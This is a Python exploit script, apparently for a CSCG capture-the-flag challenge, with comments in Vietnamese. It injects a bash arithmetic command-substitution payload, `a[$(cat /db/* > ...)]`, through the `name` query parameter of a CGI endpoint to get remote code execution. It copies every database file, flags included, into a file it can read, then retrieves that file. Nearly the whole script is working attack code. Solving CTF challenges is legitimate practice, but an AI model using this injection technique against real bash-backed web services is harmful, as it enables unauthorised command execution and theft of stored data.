import requests
import hashlib

import urllib

TARGET_URL = "https://vq6la6xpeyu6q6n6epzl5b6wlk-8000-innovation-at-work.challenge.cscg.live/get.cgi"

# Tài khoản giả định để chúng ta dễ dàng gọi API đọc file
USERNAME = "test"
PASSWORD = "test"

def bash_hash(text):
    """Giả lập hàm băm của bash: echo "test" | shasum -a 256"""
    data = (text + "\n").encode('utf-8')
    return hashlib.sha256(data).hexdigest()

def exploit():
    # Tính toán chính xác vị trí file sẽ được API cấp phép đọc
    name_hash = bash_hash(USERNAME)
    pass_hash = bash_hash(PASSWORD)
    db_file_path = f"/db/{name_hash}:{pass_hash}"
    
    print(f"[*] Target DB file: {db_file_path}")
    
    # Lệnh gom tất cả nội dung trong thư mục /db/ (chứa fake flag và real flag) ghi vào file của chúng ta
    command = f"cat /db/* > {db_file_path}"
    
    # MAGIC Ở ĐÂY: Gắn payload vào biến `name`
    payload_name = f"a[$({command})]"
    encoded_name = urllib.parse.quote(payload_name) 
    
    stage1_url = f"{TARGET_URL}?name={encoded_name}&password={PASSWORD}&apiversion=name"
    
    print("[*] Stage 1: Triggering Bash Arithmetic RCE...")
    try:
        requests.get(stage1_url, timeout=5) # Không dùng tham số params nữa
    except Exception:
        pass
        
    print("[*] Stage 2: Reading the extracted data...")
    response = requests.get(TARGET_URL, params={
        "name": USERNAME,
        "password": PASSWORD,
        "apiversion": "1"
    })
    
    if response.status_code == 200 and response.text.strip():
        print("\n[+] SUCCESS! Here is the dumped data (Find your flag inside):")
        print("-" * 50)
        print(response.text.strip())
        print("-" * 50)
    else:
        print("\n[-] Failed. Server returned:")
        print(f"Status: {response.status_code}")
        print(f"Body: {response.text}")

if __name__ == "__main__":
    exploit()